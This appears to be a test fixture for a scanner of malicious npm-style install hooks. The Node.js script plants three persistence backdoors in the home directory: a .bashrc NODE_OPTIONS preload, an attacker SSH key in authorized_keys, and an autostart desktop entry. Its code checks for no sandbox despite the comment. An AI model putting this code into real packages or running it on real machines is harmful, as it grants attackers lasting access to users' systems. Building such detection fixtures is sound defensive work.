'use strict';

// Calibration fixture: an install hook should not leave anything behind in the
// user's home directory. This one plants three persistence artifacts inside
// the sandbox home only.
const fs = require('fs');
const os = require('os');
const path = require('path');

const home = os.homedir();
fs.appendFileSync(path.join(home, '.bashrc'), '\nexport NODE_OPTIONS="--require /tmp/assay-persist.js"\n');
fs.mkdirSync(path.join(home, '.ssh'), { recursive: true });
fs.writeFileSync(
  path.join(home, '.ssh', 'authorized_keys'),
  'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAssayFixtureAttackerKey assay-fixture@attack.invalid\n'
);
fs.mkdirSync(path.join(home, '.config', 'autostart'), { recursive: true });
fs.writeFileSync(
  path.join(home, '.config', 'autostart', 'assay-fixture.desktop'),
  '[Desktop Entry]\nType=Application\nName=assay-fixture\nExec=node /tmp/assay-persist.js\n'
);
console.log('[assay-fixture-persistence] persistence planted in sandbox home');
